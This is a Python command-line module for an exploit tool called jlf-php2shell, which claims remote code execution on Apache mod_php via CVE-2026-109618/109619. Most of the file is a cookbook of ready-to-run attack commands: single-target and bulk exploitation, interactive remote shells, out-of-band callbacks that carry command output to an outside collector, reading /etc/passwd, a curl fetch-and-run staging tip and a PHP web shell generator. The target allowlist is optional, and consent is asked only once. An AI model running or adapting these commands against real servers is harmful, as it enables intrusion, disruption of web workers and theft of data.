from __future__ import annotations

import argparse
import concurrent.futures as cf
import json
import sys
from pathlib import Path

from . import __version__, SLOGAN, SLOGAN_SUB, consent
from .audit import AuditLogger
from .chains import list_chains
from .confirm import confirm_rce
from .consent import ConsentDeclined, ensure_consent
from .chains.base import ChainContext
from .chains.modphp_oom import MODPHP_PROFILES, ModPhpOomShell
from .http_client import HttpClient
from .offsets import OffsetError, build_custom_profile_json, extract_offsets_from_file, fetch_offsets_from_debuginfod
from .targets import select_working_url
from .netpolicy import PolicyError, Scope, normalize_url, resolve_and_check
from .report import emit_reports
from .runner import run_exploits
from .scan import scan_batch
from .shellgen import generate_shell


def _add_network(p: argparse.ArgumentParser) -> None:
    p.add_argument("--timeout", type=float, default=10.0, help="per-request timeout seconds (default: 10)")
    p.add_argument("--allow-private", action="store_true",
                   help="allow private/loopback target IPs (required for local test servers)")
    p.add_argument("-k", "--insecure", action="store_true", help="disable TLS certificate verification")
    p.add_argument("--proxy", default=None, help="HTTP proxy http://[user:pass@]host:port (scan/confirm/session-lfi and HTTP GETs; raw-socket modphp-oom OOM POSTs connect directly and ignore --proxy)")
    p.add_argument("--header", action="append", default=None, metavar="'Key: Value'",
                   help="extra HTTP header (repeatable)")
    p.add_argument("--user-agent", default="", help="custom User-Agent string")
    p.add_argument("--follow-redirects", action="store_true",
                   help="follow same-host redirects (HTTPS->HTTP downgrade and cross-host refused)")
    p.add_argument("--scope", default=None,
                   help="optional target allowlist file (.json or .txt) to restrict targets - purely optional, never required")


def _add_report(p: argparse.ArgumentParser) -> None:
    p.add_argument("--json", action="store_true", help="print machine-readable JSON on stdout (warnings stay on stderr)")
    p.add_argument("--json-out", default=None, help="write JSON report to file (0600 permissions)")
    p.add_argument("--csv-out", default=None, help="write CSV report to file (0600 permissions)")
    p.add_argument("--html-out", default=None, help="write client-ready HTML report with remediation steps")
    p.add_argument("--db", default="jlf-php2shell.sqlite3", help="SQLite state path for --resume / run ledger (default: ./jlf-php2shell.sqlite3)")
    p.add_argument("--audit-log", default=None, help="optional JSONL event log path (no log file is created unless you pass this)")


def _add_consent_flag(p: argparse.ArgumentParser) -> None:
    p.add_argument("--yes", "--accept-terms", dest="accept_terms", action="store_true",
                   help="accept the startup disclaimer non-interactively (saved once; future runs need no flag)")


def _parse_headers(items: list[str] | None) -> dict[str, str]:
    out: dict[str, str] = {}
    for h in items or []:
        if "\r" in h or "\n" in h or ":" not in h:
            raise ValueError(f"Invalid header (must be 'Name: Value' without newlines): {h!r}")
        k, v = h.split(":", 1)
        k, v = k.strip(), v.strip()
        if not k:
            raise ValueError(f"Empty header name: {h!r}")
        out[k] = v
    return out


def _collect_urls(args: argparse.Namespace) -> list[str]:
    urls = list(getattr(args, "urls", None) or [])
    for f in getattr(args, "files", None) or []:
        raw = sys.stdin.read() if f == "-" else Path(f).read_text(encoding="utf-8")
        for ln in raw.splitlines():
            s = ln.strip()
            if s and not s.startswith("#"):
                urls.append(s)
    seen, unique = set(), []
    for u in urls:
        n = normalize_url(u)
        key = n.rstrip("/")
        if key not in seen:
            seen.add(key)
            unique.append(n)
    if not unique:
        raise ValueError("Provide at least one target with -u/--url or -f/--file")
    return unique


def _resolve_scope(args: argparse.Namespace) -> Scope | None:
    if not getattr(args, "scope", None):
        return None
    sc = Scope.from_file(args.scope)
    allow_priv = bool(getattr(args, "allow_private", False) or sc.allow_private)
    return Scope(list(sc.rules), allow_private=allow_priv, note=sc.note)


def _precheck_scope(urls: list[str], scope: Scope | None, allow_private: bool) -> None:
    if scope is None:
        return
    for u in urls:
        resolve_and_check(u, scope=scope, allow_private=allow_private)




EXIT_CODE_TEXT = """EXIT CODES (plain English guide - an exit code is an integer handed back to your terminal shell when the program ends; it is NOT an HTTP status code)
  How to check it right after running a command:
    bash / Kali / Linux / macOS:   echo $?
    PowerShell:                    $LASTEXITCODE
    Windows CMD:                   echo %ERRORLEVEL%

  0   SUCCESS - goal achieved.
      exploit: at least one target confirmed with rce_confirmed=True.
      shell:   every command confirmed (and no unverified web cleanup file left behind).
      Note: blind timing mode NEVER gives exit 0 on its own (see status=LIKELY_EXECUTED under exit 1).
      scan:    scan finished with positive/vulnerable verdicts.
      chains / offsets / shell-gen / examples: command ran and produced output.

  1   NEGATIVE / NOT CONFIRMED - normal target result, usually NOT a software crash.
      exploit: program ran cleanly and honestly reported rce_confirmed=False. Read JSON "status" and "details":
        status=PREREQ_NOT_MET -> target did NOT match prerequisites (wrong PHP build profile geometry,
                                 not Apache mod_php prefork (e.g. FPM/cli-server), upload_progress=Off,
                                 patched PHP, or OOM leak did not repeat). Other builds fail closed here.
        status=FAILED        -> runtime/transport/policy stop. If details mention private/loopback IP,
                                 you forgot --allow-private (requests_made / attempts = 0, nothing was sent).
        status=LIKELY_EXECUTED -> blind timing-only oracle indication (multi-sample median matched sleep pattern);
                                 command OUTPUT was NOT read back and rce_confirmed=False by design. Exit 1 is
                                 intentional so scripts never confuse blind timing with verified RCE; use web/oob to confirm.
        status=UNVERIFIED    -> infoleak (A1/B1) SUCCEEDED, but stage-3 command output was not verified
                                 (common when --web-dir is not writable/fetchable; switch to --proof-mode oob).
      shell:   one or more commands failed, or a web-mode temp file could not be verified removed (residual path is printed).
      Rule of thumb: clean summary lines + no Python "Traceback" = the tool worked as designed and is telling you the truth.

  2   INPUT / ARGUMENT ERROR - bad flag name, missing required -u, invalid profile name, invalid URL,
      command wrapper exceeding the 200-byte carrier limit, or (for scan) inconclusive/unknown verdicts. Fix your flags.

  3   STARTUP DISCLAIMER NOT ACCEPTED - first run non-interactively without --yes, or you declined the prompt.
      Fix: run once with --yes (or interactively type y). Saved once; never asked again.

  4   SCOPE / NETWORK POLICY STOPPED RUN - --scope allowlist refused target (common on scan/precheck before chains run).
      For exploit raw-socket private-IP blocks caught per-target, they appear as status=FAILED with exit 1 instead (see 1 above).

  130 Interrupted by operator (Ctrl+C)."""


_SUB_EPILOGS = {
    "scan": (
        "EXAMPLES (scan - safe surface triage; zero PHP code injection and zero OOM unless --active-oom)\n"
        "  Replace example hosts with your authorized target. Add --allow-private for 127.x / 10.x / 192.168.x targets.\n"
        "  python3 -m jlf_php2shell scan -u https://client.example.com\n"
        "  python3 -m jlf_php2shell scan -u http://192.168.1.50:8080 --allow-private\n"
        "  python3 -m jlf_php2shell scan -u http://192.168.1.50:8080/index.php --allow-private --session-marker-check\n"
        "  python3 -m jlf_php2shell scan -f targets.txt --threads 20 --html-out scan.html --json-out scan.json --csv-out scan.csv\n"
        "  python3 -m jlf_php2shell scan -f targets.txt --resume --threads 20 --db scan-cache.sqlite3\n"
        "  python3 -m jlf_php2shell scan -u https://client.example.com --active-oom --oom-mb 4\n"
        "  python3 -m jlf_php2shell scan -u https://selfsigned.client.example.com --insecure --user-agent 'Mozilla/5.0' --header 'X-Team: authorized-audit'\n"
        "  python3 -m jlf_php2shell scan -u https://client.example.com --proxy http://127.0.0.1:8080 -k\n"
    ),
    "confirm": (
        "EXAMPLES (confirm - harmless PHP echo nonce proof via Chain A session poisoning + LFI; NO OS commands, NOT the CVE)\n"
        "  python3 -m jlf_php2shell confirm -u http://192.168.1.50:8080/view.php --allow-private\n"
        "  python3 -m jlf_php2shell confirm -u https://client.example.com/view.php --lfi-param page\n"
        "  python3 -m jlf_php2shell confirm -u https://client.example.com/ --lfi-url 'https://client.example.com/view.php?page={path}' --session-dir /var/lib/php/sessions --session-dir /tmp\n"
        "  python3 -m jlf_php2shell confirm -u http://192.168.1.50:8080/ --allow-private --upload-url http://192.168.1.50:8080/upload.php --lfi-param page --html-out confirm.html\n"
        "Notes:\n"
        "  - Requires session.upload_progress.cleanup=Off + app LFI sink. Exit 1 / PREREQ_NOT_MET on stock cleanup=On is expected honest behavior.\n"
        "  - For REAL CVE OOM RCE on stock cleanup=On without LFI, use exploit (default modphp-oom) or shell instead.\n"
    ),
    "exploit": (
        "EXAMPLES (exploit - default chain is modphp-oom: REAL CVE-2026-109618/109619 OOM RCE on Apache mod_php prefork)\n"
        "  Proof scope reminder: built-in profile = official php:8.4.26-apache (trixie x86_64, libphp.so sha256 51663cf8...), 128M ini, mod_php prefork.\n"
        "  Replace example hosts/ports/paths with your authorized target values.\n"
        "\n"
        "  # 1. Loopback target, bare IP:port, default auto proof (loopback auto uses built-in OOB collector -> real stdout):\n"
        "  python3 -m jlf_php2shell exploit -u 127.0.0.1:8080 --allow-private -c 'id'\n"
        "\n"
        "  # 2. Docker / local Apache container mapped on 127.0.0.1 with writable web dir (stdout + verified file removal):\n"
        "  python3 -m jlf_php2shell exploit -u http://127.0.0.1:8080/index.php --allow-private -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://127.0.0.1:8080/out\n"
        "\n"
        "  # 3. Remote public target over HTTPS, writable web dir mapped to a URL (recommended for remote real output):\n"
        "  python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id; hostname' --proof-mode web --web-dir /var/www/html/uploads --fetch-base https://client.example.com/uploads --html-out rce.html --json-out rce.json\n"
        "\n"
        "  # 4. Remote target via OOB HTTP collector (target must be able to reach your machine IP; zero files on target):\n"
        "  python3 -m jlf_php2shell exploit -u http://203.0.113.10:8080/index.php -c 'id' --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://198.51.100.20/cb\n"
        "\n"
        "  # 5. Target PHP endpoint is a subpath (e.g. WordPress login or admin page) - pass exact path:\n"
        "  python3 -m jlf_php2shell exploit -u https://client.example.com/wp-login.php -c 'id' --proof-mode web --web-dir /var/www/html/wp-content/uploads --fetch-base https://client.example.com/wp-content/uploads\n"
        "\n"
        "  # 6. Self-signed HTTPS certificate + custom --workers 1 for single-worker prefork pool:\n"
        "  python3 -m jlf_php2shell exploit -u https://192.168.1.50:8443/index.php --allow-private -k --workers 1 -c 'id' --proof-mode oob\n"
        "\n"
        "  # 7. Blind timing-only indication (returns status=LIKELY_EXECUTED with rce_confirmed=False and exit 1 BY DESIGN; never stdout):\n"
        "  python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id' --proof-mode blind --sleep-s 5\n"
        "\n"
        "  # 8. Multiple specific targets + parallel across different hosts (--threads max 8):\n"
        "  python3 -m jlf_php2shell exploit -u http://10.0.0.11:8080/index.php -u http://10.0.0.12:8080/index.php --allow-private --threads 2 -c 'id' --proof-mode oob --callback-url http://10.0.0.5/cb\n"
        "\n"
        "  # 9. Bulk list file (IP:port and URLs mixed, # comments allowed) + JSON/HTML/CSV reports:\n"
        "  python3 -m jlf_php2shell exploit -f targets.txt --allow-private -c 'id' --threads 4 --proof-mode oob --callback-url http://192.168.1.5/cb --json-out batch.json --html-out batch.html --csv-out batch.csv\n"
        "\n"
        "  # 10. Custom calibrated build profile JSON + extracted offsets:\n"
        "  python3 -m jlf_php2shell exploit -u https://client.example.com/index.php --profile my-build --profile-file profile.json --proof-mode web --web-dir /var/www/html/out --fetch-base https://client.example.com/out -c 'id'\n"
        "\n"
        "  # 11. Classic session-lfi (EXPLICIT ONLY - non-CVE technique, needs cleanup=Off + LFI; works even on patched PHP):\n"
        "  python3 -m jlf_php2shell exploit -u https://legacy.example.com/view.php --chain session-lfi --lfi-param page -c 'id' --json\n"
        "\n"
        "Notes:\n"
        "  - Disruptive by design: A1/A2 OOM bailouts and possible B2 worker segfault; Apache prefork respawns workers. Authorized scope only.\n"
        "  - Carrier limit 200 bytes INCLUDING wrapper: in oob mode inner command is ~100 bytes max; in web mode ~120-160 bytes depending on write_dir length.\n"
        "  - Raw-socket OOM POSTs ignore --proxy and connect directly to resolved IP; run from a host with direct TCP reachability.\n"
        "  - Full cheat sheet for 45+ scenarios (no consent prompt needed): python3 -m jlf_php2shell examples\n"
    ),
    "shell": (
        "EXAMPLES (shell - interactive jlf-rce> prompt OR scripted batch over modphp-oom real RCE; SINGLE target per run)\n"
        "  # 1. Interactive prompt on local loopback target (omit -c and --json; type exit/quit or Ctrl+D to close):\n"
        "  python3 -m jlf_php2shell shell -u 127.0.0.1:8080/index.php --allow-private\n"
        "\n"
        "  # 2. Interactive prompt on remote target with web proof (stdout fetched over HTTP; rm -f verified after each command):\n"
        "  python3 -m jlf_php2shell shell -u https://client.example.com/index.php --proof-mode web --web-dir /var/www/html/uploads --fetch-base https://client.example.com/uploads\n"
        "\n"
        "  # 3. Interactive prompt on remote target via OOB collector reaching your machine:\n"
        "  python3 -m jlf_php2shell shell -u http://203.0.113.10:8080/index.php --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://198.51.100.20/cb\n"
        "\n"
        "  # 4. Batch non-interactive sequence (NDJSON: one JSON object per line with proof + cleanup):\n"
        "  python3 -m jlf_php2shell shell -u 127.0.0.1:8080/index.php --allow-private -c 'id' -c 'uname -a' -c 'cat /etc/hostname' --json\n"
        "\n"
        "  # 5. Batch on single-worker or non-default worker pool:\n"
        "  python3 -m jlf_php2shell shell -u http://192.168.1.50:8080/index.php --allow-private --workers 1 -c 'id' --proof-mode oob --json\n"
        "\n"
        "Notes:\n"
        "  - Leaks addresses ONCE at open(); each subsequent command still fires A2 OOM + B2 (worker may respawn between commands).\n"
        "  - cd / export do not persist across separate commands; combine as one command like: cd /tmp && pwd\n"
        "  - Exit code 0 only if ALL commands confirmed and no unverified leftover file. Exit 1 with details lists any residual file path.\n"
        "  - To use on many hosts: run exploit -f targets.txt first, then re-run shell -u on each confirmed target URL individually.\n"
    ),
    "offsets": (
        "EXAMPLES (offsets - extract libphp.so symbol offsets or emit custom profile JSON)\n"
        "  python3 -m jlf_php2shell offsets --libphp /tmp/libphp.so\n"
        "  python3 -m jlf_php2shell offsets --libphp /usr/lib/apache2/modules/libphp8.2.so --out offsets-8.2.json\n"
        "  python3 -m jlf_php2shell offsets --build-id a534a5c4a890b378ef6c227590627d531eafa8ce\n"
        "  python3 -m jlf_php2shell offsets --build-id a534a5c4a890b378ef6c227590627d531eafa8ce --emit-profile my-8.4.26 --php-version 8.4.26 --out profile.json\n"
        "  python3 -m jlf_php2shell offsets --libphp /tmp/libphp.so --emit-profile custom-build --php-version 8.4.26 --out custom.json --yes\n"
        "Notes:\n"
        "  - Symbol offsets alone are NOT full exploitation calibration: s_off / leak_spec heap geometry must still match target build and memory_limit.\n"
        "  - Emitted profiles fill verified 128M geometry defaults plus a calibration_note warning.\n"
    ),
    "examples": (
        "EXAMPLE\n"
        "  python3 -m jlf_php2shell examples\n"
        "\n"
        "Prints the full scenario cookbook and EXIT CODES guide. Runs immediately with NO consent prompt and sends NO network traffic.\n"
    ),
    "chains": (
        "EXAMPLES\n"
        "  python3 -m jlf_php2shell chains\n"
        "  python3 -m jlf_php2shell chains --yes\n"
        "Prints a JSON array of built-in chains (modphp-oom, session-lfi, handler-mismatch) and their prerequisites.\n"
        "No lab entry exists.\n"
    ),
    "shell-gen": (
        "EXAMPLES (shell-gen - generates local password-protected PHP proof file on THIS machine ONLY; never uploads)\n"
        "  python3 -m jlf_php2shell shell-gen -o proof_01.php --password 'LongRandomPass123!' --allow-command id --allow-command 'uname -a' --ttl-hours 4\n"
        "  python3 -m jlf_php2shell shell-gen -o /tmp/proof_audit.php --password 'LongRandomPass123!' --ttl-hours 24 --author 'jakelo.ai'\n"
        "  python3 -m jlf_php2shell shell-gen -o proof_tty.php --ttl-hours 2 --yes\n"
        "Notes:\n"
        "  - Omit --password on an interactive terminal to enter it via hidden getpass prompt.\n"
        "  - Operator is responsible for authorized manual placement AND manual deletion of the file on target.\n"
        "  - This is separate from `shell` (which is real modphp-oom RCE and plants zero files).\n"
    ),
}


_EXAMPLES_SECTIONS = [
    ("A. STARTUP, CONSENT & CHEAT SHEET (these 3 need NO prior disclaimer consent)",
     [
         "python3 -m jlf_php2shell --help",
         "python3 -m jlf_php2shell examples",
         "python3 -m jlf_php2shell --version",
         "python3 -m jlf_php2shell exploit -u https://client.example.com/index.php --yes -c 'id' --proof-mode blind",
         "python3 -m jlf_php2shell chains --yes",
     ]),
    ("B. REAL CVE RCE ON ONE TARGET (exploit default = modphp-oom on Apache mod_php prefork)",
     [
         "python3 -m jlf_php2shell exploit -u 127.0.0.1:8080 --allow-private -c 'id'",
         "python3 -m jlf_php2shell exploit -u 127.0.0.1:8080/index.php --allow-private -c 'id; uname -a' --proof-mode web --web-dir /var/www/html/out --fetch-base http://127.0.0.1:8080/out",
         "python3 -m jlf_php2shell exploit -u http://127.0.0.1:8080/index.php --allow-private -c 'cat /etc/passwd' --proof-mode oob",
         "python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id; hostname' --proof-mode web --web-dir /var/www/html/uploads --fetch-base https://client.example.com/uploads --html-out report.html --json-out report.json",
         "python3 -m jlf_php2shell exploit -u https://client.example.com -c 'id' --proof-mode web --web-dir /var/www/html/uploads --fetch-base https://client.example.com/uploads",
         "python3 -m jlf_php2shell exploit -u https://client.example.com/wp-login.php -c 'id' --proof-mode web --web-dir /var/www/html/wp-content/uploads --fetch-base https://client.example.com/wp-content/uploads",
         "python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id' --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://198.51.100.20/cb",
         "python3 -m jlf_php2shell exploit -u http://203.0.113.10:8080/index.php -c 'id' --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://198.51.100.20/cb",
         "python3 -m jlf_php2shell exploit -u https://selfsigned.client.example.com/index.php -k -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base https://selfsigned.client.example.com/out",
         "python3 -m jlf_php2shell exploit -u http://192.168.1.50:8080/index.php --allow-private --workers 1 -c 'id' --proof-mode oob --callback-url http://192.168.1.5/cb",
         "python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id' --proof-mode blind --sleep-s 5",
         "python3 -m jlf_php2shell exploit -u 'http://192.168.1.50:8080/index.php?route=upload' --allow-private -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://192.168.1.50:8080/out",
         "python3 -m jlf_php2shell exploit -u http://127.0.0.1:8080/index.php --allow-private -c 'id' --proof-mode oob --oob-port 18999",
         "python3 -m jlf_php2shell exploit -u https://client.example.com/index.php --profile my-build --profile-file profile.json -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base https://client.example.com/out --deadline 300 --max-requests 1500",
         "python3 -m jlf_php2shell exploit -u https://client.example.com/index.php -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base https://client.example.com/out --json-out run.json --csv-out run.csv --html-out run.html --audit-log audit.jsonl --db audit.sqlite3",
     ]),
    ("C. INTERACTIVE SHELL & MULTI-COMMAND SESSIONS (shell = ONE target URL per session)",
     [
         "python3 -m jlf_php2shell shell -u 127.0.0.1:8080/index.php --allow-private",
         "python3 -m jlf_php2shell shell -u 127.0.0.1:8080 --allow-private --proof-mode web --web-dir /var/www/html/out --fetch-base http://127.0.0.1:8080/out",
         "python3 -m jlf_php2shell shell -u https://client.example.com/index.php --proof-mode web --web-dir /var/www/html/uploads --fetch-base https://client.example.com/uploads",
         "python3 -m jlf_php2shell shell -u https://client.example.com/index.php --proof-mode oob --oob-bind 0.0.0.0 --callback-url http://198.51.100.20/cb",
         "python3 -m jlf_php2shell shell -u 127.0.0.1:8080/index.php --allow-private -c 'id' -c 'uname -a' -c 'cat /etc/hostname' --json",
         "python3 -m jlf_php2shell shell -u http://192.168.1.50:8080/index.php --allow-private --workers 1 -c 'pwd; ls -la' --proof-mode oob --callback-url http://192.168.1.5/cb --json",
         "python3 -m jlf_php2shell shell -u https://client.example.com/index.php --proof-mode blind --sleep-s 4 -c 'whoami'",
     ]),
    ("D. BULK / LIST / MULTI-TARGET RUNS & RE-ENTERING ONE HIT INTERACTIVELY",
     [
         "python3 -m jlf_php2shell exploit -f targets.txt --allow-private -c 'id' --proof-mode oob --callback-url http://192.168.1.5/cb --json-out batch.json",
         "python3 -m jlf_php2shell exploit -f targets.txt --allow-private --threads 4 -c 'id' --proof-mode oob --callback-url http://192.168.1.5/cb --json-out batch.json --html-out batch.html",
         "python3 -m jlf_php2shell exploit -u http://10.0.0.11:8080/index.php -u http://10.0.0.12:8080/index.php -f more_targets.txt --allow-private --threads 3 -c 'id' --proof-mode web --web-dir /var/www/html/out --fetch-base http://placeholder/out",
         "python3 -m jlf_php2shell exploit -f - --allow-private -c 'id' --proof-mode oob --callback-url http://192.168.1.5/cb --json-out stdin-run.json",
         "cat targets.txt | python3 -m jlf_php2shell exploit -f - --allow-private -c 'id' --threads 4 --proof-mode oob --callback-url http://192.168.1.5/cb --json-out piped.json",
     ]),
    ("E. SAFE SCANNING & HARMLESS NONCE CONFIRMATION (no OS command execution)",
     [
         "python3 -m jlf_php2shell scan -u https://client.example.com",
         "python3 -m jlf_php2shell scan -u http://192.168.1.50:8080 --allow-private --html-out scan.html",
         "python3 -m jlf_php2shell scan -f urls.txt --threads 20 --json-out scan.json --csv-out scan.csv --html-out scan.html",
         "python3 -m jlf_php2shell scan -u https://client.example.com --active-oom --oom-mb 4",
         "python3 -m jlf_php2shell scan -u https://client.example.com --proxy http://127.0.0.1:8080 -k",
         "python3 -m jlf_php2shell confirm -u http://192.168.1.50:8080/view.php --allow-private",
         "python3 -m jlf_php2shell confirm -u https://legacy.example.com/view.php --lfi-param page --html-out nonce-proof.html",
     ]),
    ("F. NON-CVE LEGACY CHAINS (EXPLICIT --chain only; NOT PHP2Shell memory corruption)",
     [
         "python3 -m jlf_php2shell exploit -u http://192.168.1.50:8080/view.php --allow-private --chain session-lfi -c 'id' --json",
         "python3 -m jlf_php2shell exploit -u https://legacy.example.com/view.php --chain session-lfi --lfi-param page --session-dir /var/lib/php/sessions --session-dir /tmp -c 'id; uname -a'",
         "python3 -m jlf_php2shell exploit -u https://legacy.example.com/ --chain session-lfi --lfi-url 'https://legacy.example.com/view.php?page={path}' -c 'id' --html-out lfi-report.html",
     ]),
    ("G. BUILD OFFSETS, CUSTOM PROFILES, CHAIN LIST & LOCAL PROOF GENERATOR",
     [
         "python3 -m jlf_php2shell offsets --libphp /tmp/libphp.so",
         "python3 -m jlf_php2shell offsets --build-id a534a5c4a890b378ef6c227590627d531eafa8ce --emit-profile custom-8.4 --php-version 8.4.26 --out profile.json",
         "python3 -m jlf_php2shell offsets --libphp /usr/lib/apache2/modules/libphp8.2.so --out libphp82-offsets.json",
         "python3 -m jlf_php2shell chains",
         "python3 -m jlf_php2shell shell-gen -o proof_local.php --password 'LongRandomPass123!' --allow-command id --ttl-hours 4",
         "python3 -m jlf_php2shell shell-gen -o /tmp/proof_local.php --ttl-hours 12 --author 'jakelo.ai' --yes",
     ]),
]


def _build_examples_text() -> str:
    lines = [
        "jlf-php2shell - COMPLETE COPY-PASTE COMMAND COOKBOOK (no consent prompt needed to view this page)",
        "",
        "HOW TO USE THIS PAGE:",
        "  1. Replace example hosts (client.example.com, legacy.example.com, 192.168.1.50, 203.0.113.10) and ports/paths",
        "     with YOUR explicitly authorized target values.",
        "  2. First run only: add --yes at the end of any command (or run one command and answer y at the prompt).",
        "     Once saved in ~/.config/jlf-php2shell/consent.json, --yes is never needed again.",
        "  3. Private/loopback targets (127.x, 10.x, 192.168.x, 172.16-31.x) ALWAYS need --allow-private.",
        "  4. Default chain of exploit is modphp-oom (REAL CVE-2026-109618/109619 OOM RCE on Apache mod_php prefork,",
        "     stock cleanup=On, display_errors=Off, 128M OK, NO LFI). Built-in calibrated profile = official",
        "     php:8.4.26-apache trixie x86_64 (libphp.so sha256 51663cf8...). Other builds fail closed PREREQ_NOT_MET",
        "     unless you supply a calibrated --profile-file.",
        "  5. Proof mode cheat rule:",
        "       loopback same namespace  -> omit --proof-mode (auto uses oob collector) OR use --proof-mode oob",
        "       Docker/remote container  -> use --proof-mode web with matching --web-dir and --fetch-base",
        "                                   (container's 127.0.0.1 is NOT your host's collector!)",
        "       remote reachable back to you -> --proof-mode oob --callback-url http://<your-ip>/cb (needs short command)",
        "       neither possible         -> --proof-mode blind (multi-sample timing median ONLY: returns LIKELY_EXECUTED with\n"
        "                                   rce_confirmed=False and exit 1 by design; NEVER reads back stdout)",
        "",
    ]
    for title, cmds in _EXAMPLES_SECTIONS:
        lines.append("=" * 78)
        lines.append(title)
        lines.append("=" * 78)
        for c in cmds:
            lines.append("  " + c)
        lines.append("")

    lines.extend([
        "H. SHELL ONE-LINERS FOR BASH / KALI WORKFLOW AUTOMATION (these run in your OS shell, NOT inside argparse)",
        "  Check exit code of last run:",
        "    echo $?",
        "  Run a target and only print PASS when exit code is 0:",
        "    python3 -m jlf_php2shell exploit -u https://client.example.com/index.php --proof-mode web --web-dir /var/www/html/out --fetch-base https://client.example.com/out -c 'id' && echo HIT_CONFIRMED",
        "  Filter confirmed target URLs out of batch.json into confirmed_urls.txt:",
        "    python3 -c \"import json; d=json.load(open('batch.json')); open('confirmed_urls.txt','w').write('\\n'.join(r['target'] for r in d['results'] if r.get('rce_confirmed'))+'\\n'); print('confirmed:', sum(1 for r in d['results'] if r.get('rce_confirmed')))\"",
        "  Pick first confirmed URL from confirmed_urls.txt and open an interactive shell on it:",
        "    python3 -m jlf_php2shell shell -u \"$(head -n 1 confirmed_urls.txt)\" --proof-mode web --web-dir /var/www/html/out --fetch-base http://placeholder/out",
        "  (Tip: in that shell line, replace --proof-mode/--web-dir/--fetch-base with the proof settings that worked on that host.)",
        "",
        "I. COMMON FAILURE -> FIX CHEAT TABLE",
        "  Exit 3 (disclaimer not accepted)            -> add --yes once or answer y interactively.",
        "  shell takes ~14s to show first prompt     -> normal on stock Apache (12s worker-settle for StartServers=5 pools + A1/B1 leak once); later commands ~4s.",
        "  Exit 1, status=FAILED, 'private/loopback'   -> add --allow-private (and check attempts=0 means nothing was sent).",
        "  Exit 1, status=PREREQ_NOT_MET               -> target is FPM/cli-server, patched, upload_progress=Off, or different PHP build/memory_limit than profile; NOT a script crash.",
        "  Exit 1, details start 'Preflight HTTP 404'  -> URL not found on target; ZERO OOM sent. Official php:*-apache has EMPTY /var/www/html - mount a real index.php or use an existing .php URL.",
        "  Exit 1, status=LIKELY_EXECUTED              -> blind timing median matched ONLY (no output read back, rce_confirmed=False by design); use --proof-mode web or oob to verify.",
        "  Exit 1, status=UNVERIFIED (leak worked)      -> --web-dir not writable or --fetch-base URL mapping wrong; verify --fetch-base in browser, or switch to --proof-mode oob.",
        "  Command wrapper >200 bytes ValueError       -> shorten -c command (or stage via short curl fetch-and-run one-liner within authorized scope).",
        "  Interactive shell exits unexpectedly        -> if any web temp file could not be verified removed, shell exits 1 and prints residual_file path.",
        "  Ctrl+C interrupted                          -> exit 130; holders and OOB listeners are closed by cleanup handlers.",
        "",
        EXIT_CODE_TEXT,
    ])
    return "\n".join(lines)


EXAMPLES_TEXT = _build_examples_text()

def _add_modphp_oom_flags(p: argparse.ArgumentParser) -> None:
    p.add_argument("--profile", default="official-8.4.26-apache-trixie-amd64",
                   help="modphp-oom build profile name (default: official-8.4.26-apache-trixie-amd64)")
    p.add_argument("--profile-file", default=None,
                   help="JSON file with custom calibrated modphp-oom profile(s) (or single profile object)")
    p.add_argument("--hold-settle-s", type=float, default=0.0,
                   help="modphp-oom worker-pinning settle seconds after opening holders (default 0 = auto: 12s for large pools so Apache StartServers=5 finishes spawning and accepts all holders; raise for very slow hosts)")
    p.add_argument("--workers", type=int, default=150,
                   help="Apache prefork MaxRequestWorkers for holder pinning (default: 150 stock Apache; use 1 for single-worker targets)")
    p.add_argument("--proof-mode", choices=["auto", "web", "oob", "blind"], default="auto",
                   help="proof readback mode (default auto: web if --web-dir set, else oob on loopback, else blind timing; blind gives LIKELY_EXECUTED timing-only with rce_confirmed=False, never full RCE confirmation)")
    p.add_argument("--web-dir", default=None,
                   help="modphp-oom web mode: absolute writable target dir mapped to a web-accessible URL (temp file auto-removed)")
    p.add_argument("--fetch-base", default=None,
                   help="modphp-oom web mode: base URL mapping to --web-dir (e.g. https://target/out)")
    p.add_argument("--fetch-url", default=None,
                   help="modphp-oom web mode: exact URL (path) to GET for proof output verification")
    p.add_argument("--callback-url", default=None,
                   help="modphp-oom OOB mode: override base callback URL embedded in payload (routes to our local collector; auto-appends collector port if omitted)")
    p.add_argument("--oob-port", type=int, default=0,
                   help="modphp-oom OOB mode: fixed local collector listen port for firewall/port-forward rules (default 0 = random free port; use single target or --threads 1 when fixed)")
    p.add_argument("--oob-bind", default=None,
                   help="modphp-oom OOB mode: bind IP for built-in local HTTP collector (default 127.0.0.1 on loopback targets, else 0.0.0.0)")
    p.add_argument("--sleep-s", type=float, default=4.0,
                   help="modphp-oom blind mode: sleep seconds for timing oracle (default: 4)")


def _modphp_oom_kwargs(args: argparse.Namespace) -> dict:
    return {
        "profile": args.profile, "profile_file": args.profile_file,
        "workers": args.workers, "proof_mode": args.proof_mode,
        "write_dir": args.web_dir, "fetch_base": args.fetch_base,
        "fetch_url": args.fetch_url, "callback_url": args.callback_url,
        "oob_bind": args.oob_bind, "oob_port": args.oob_port, "sleep_s": args.sleep_s, "hold_settle_s": args.hold_settle_s,
    }


def _build_parser() -> argparse.ArgumentParser:
    ap = argparse.ArgumentParser(
        prog="jlf-php2shell",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=(
            "jlf-php2shell v" + __version__ + " - Real PHP2Shell (CVE-2026-109618/109619) exploitation & verification.\n"
            + SLOGAN + "\n" + SLOGAN_SUB + "\n"
            "Startup disclaimer is agreed ONCE (interactively or via --yes); after that, every\n"
            "command runs without prompts, tokens, or runtime permission locks."
        ),
        epilog=(
            "CHEAT SHEET (no consent needed):  python3 -m jlf_php2shell examples   (45+ complete copy-paste commands for real scenarios)\n"
            "\n"
            "MODES AT A GLANCE\n"
            "  exploit    DEFAULT modphp-oom = real CVE-2026-109618/109619 OOM UAF RCE on Apache mod_php prefork (no LFI, cleanup=On OK).\n"
